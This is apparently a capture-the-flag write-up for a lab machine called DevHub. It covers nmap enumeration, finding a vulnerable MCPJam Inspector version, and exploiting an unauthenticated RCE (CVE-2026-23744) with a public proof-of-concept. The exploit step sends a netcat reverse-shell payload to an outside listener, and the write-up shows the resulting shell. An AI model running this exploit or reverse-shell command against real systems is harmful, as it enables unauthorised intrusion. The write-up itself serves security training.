## DevHub

Medium - Linux

IP : 10.129.10.155

### Enumeration

```
$ sudo nmap -sV -Pn 10.129.10.155
Starting Nmap 7.95 ( https://nmap.org ) at 2026-06-04 03:25 EDT
Nmap scan report for 10.129.10.155
Host is up (0.0077s latency).
Not shown: 998 filtered tcp ports (no-response)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.15 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.18.0 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 12.72 seconds
```
Port 80 redirect to http://devhub.htb/ so we need to add to hosts file

```
$ cat /etc/hosts
127.0.0.1	localhost
127.0.1.1	pwnbox7.1

# The following lines are desirable for IPv6 capable hosts
::1     localhost ip6-localhost ip6-loopback
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters
127.0.0.1 localhost
127.0.1.1 htb-6gfmekxxr6 htb-6gfmekxxr6.htb-cloud.com
10.129.10.155 devhub.htb
```
<img width="1917" height="907" alt="immagine" src="https://github.com/user-attachments/assets/47df05b5-b7f3-4954-a479-1afd0aa16cbd" />

We can see that at port 6274 there is MCPJam Inspector and at port 8888 (Internal Only) there is an Analytics Dashboard

<img width="1915" height="907" alt="immagine" src="https://github.com/user-attachments/assets/a8213227-07e8-4a0c-b02f-7c782afc9228" />

On the Settings page we found the version of MCPJam (v1.4.2). This version is vulnerable to Remote Code Execution via a simple HTTP request (CVE-2026-23744)

We can use this PoC to exploit it: https://github.com/d3vn0mi/CVE-2026-23744-POC

```
$ python3 exploit.py -t devhub.htb -p 6274 -c 'rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc 10.10.15.94 9001 > /tmp/f
'


   _____ _   _ _____      ____   ___ ____   __        ____  _____ ______ _  _  _  _
  / ____| \ | |  ___|    |___ \ / _ \___ \ / /_      |___ \|___ /|____  | || || || |
 | |    |  \| | |__   ___  __) | | | |__) | '_ \ _____ __) | |_ \   / /| || || || |
 | |    | . ` |  __| |___||__ <| | | |__ <| (_) |_____|__ < ___) | / / |__   _   _|
 | |____|_|\__|  |___      ___) | |_| |__) |\___/     ___) |____/ / /     | | | |
  \_____|     |_____|     |____/ \___/____/           |____/      /_/      |_| |_|

  [ MCP Server Unauthenticated RCE — Proof of Concept ]
  [ Author: d3vn0mi | For authorised security testing only ]

  [*] Probing devhub.htb:6274 (timeout 30s) ...
  [+] Target is up and reachable.

  [*] Target URL : http://devhub.htb:6274/api/mcp/connect
  [*] Command    : rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc 10.10.15.94 9001 > /tmp/f

  [*] Server ID  : rce_exploit

  [*] Sending exploit payload ...
  [!] Request timed out — command may still have executed.
  [+] Payload delivered successfully.

  [+] CVE-2026-23744 exploit completed.
```
And we got a reverse shell

```
$ nc -lnvp 9001
Listening on 0.0.0.0 9001

Connection received on 10.129.10.155 50832
bash: cannot set terminal process group (1068): Inappropriate ioctl for device
bash: no job control in this shell
mcp-dev@devhub:/opt/mcpjam/node_modules/@mcpjam/inspector$
```
We are logged as the mcp-dev user, in his home directory there's no flag.

